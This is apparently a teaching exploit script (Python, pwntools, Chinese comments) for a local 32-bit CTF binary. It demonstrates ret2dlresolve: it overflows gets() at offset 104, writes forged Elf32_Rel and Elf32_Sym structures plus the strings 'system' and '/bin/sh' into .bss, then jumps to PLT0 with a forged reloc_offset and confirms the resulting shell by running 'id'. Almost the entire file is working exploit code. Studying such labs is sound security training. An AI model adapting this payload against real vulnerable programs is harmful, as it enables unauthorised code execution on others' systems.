#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 高级题：ret2dlresolve
#   题目：32 位、Partial RELRO、No PIE，只导入 gets 和 puts，没有 system 也没有 /bin/sh。
#   思路：伪造 Elf32_Rel、Elf32_Sym 和字符串写进 .bss，再调用 PLT0 并传入伪造的
#         reloc_offset，让 _dl_runtime_resolve 按名字解析出 system。
#   难点：符号下标要避开 .gnu.version 校验，本题扫描后选 sym_index = 997。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2dlresolve/ret2dlresolve')

OFFSET = 104                          # 第一次溢出：gets(buf)
PLT0 = elf.get_section_by_name('.plt').header.sh_addr
RELPLT = elf.get_section_by_name('.rel.plt').header.sh_addr
DYNSYM = elf.get_section_by_name('.dynsym').header.sh_addr
DYNSTR = elf.get_section_by_name('.dynstr').header.sh_addr
BUF = elf.symbols['buf']
MAIN = elf.symbols['main']

REL_OFF, SH_OFF, NAME_OFF, SYM_OFF, SCRATCH_OFF = 0x00, 0x08, 0x10, 0x1c, 0x300
sym_addr = BUF + SYM_OFF
sym_index = (sym_addr - DYNSYM) // 16
st_name = (BUF + NAME_OFF) - DYNSTR
r_info = (sym_index << 8) | 0x7
reloc_offset = (BUF + REL_OFF) - RELPLT

title("8/8（高级）", "ret2dlresolve —— 让动态链接器替我们解析 system")
show_checksec(elf)
kv("关键地址", "PLT0=%#x  .rel.plt=%#x  .dynsym=%#x  .dynstr=%#x  buf=%#x"
   % (PLT0, RELPLT, DYNSYM, DYNSTR, BUF))
kv("伪造下标", "sym_index=%d  sym_addr=%#x  st_name=%#x  reloc_offset=%#x"
   % (sym_index, sym_addr, st_name, reloc_offset))

step("在 .bss 里伪造三件套（第一次溢出用 gets 写进去）")
note("buf+0x00  Elf32_Rel：r_offset=%#x  r_info=(%d<<8)|7" % (BUF + SCRATCH_OFF, sym_index))
note("buf+0x08  \"/bin/sh\\0\"（system 的参数）")
note("buf+0x10  \"system\\0\"（伪造的函数名）")
note("buf+0x1c  Elf32_Sym：st_name=%#x, st_info=0x12" % st_name)
note("sym_index 要选得让 versym[sym_index] 落在 0/1，否则会在 ld.so 里崩")
note("这一页的细节见报告 5.3 节：扫描 .gnu.version 找合法下标")

fake = b''
fake += p32(BUF + SCRATCH_OFF) + p32(r_info)
fake += b'/bin/sh\x00'
fake += b'system\x00'
fake = fake.ljust(SYM_OFF, b'\x00')
fake += p32(st_name) + p32(0) + p32(0) + p8(0x12) + p8(0) + p16(0)
assert b'\n' not in fake, '伪造数据里不能出现换行符'

io = process(elf.path)
io.recvuntil(b'Welcome to ret2dlresolve~!\n')

step("阶段一：gets(buf) 把伪造结构写进 .bss，然后返回 main")
io.sendline(b'A' * OFFSET + p32(elf.plt['gets']) + p32(MAIN) + p32(BUF))
time.sleep(0.2)
io.sendline(fake)

io.recvuntil(b'Welcome to ret2dlresolve~!\n')

step("阶段二：调用 PLT0 + 伪造的 reloc_offset，触发 _dl_runtime_resolve")
note("栈布局：[PLT0][reloc_offset][假返回地址][参数 = &\"\\bin/sh\"]")
io.sendline(b'A' * OFFSET + p32(PLT0) + p32(reloc_offset & 0xffffffff)
            + p32(0xdeadbeef) + p32(BUF + SH_OFF))

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2dlresolve==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
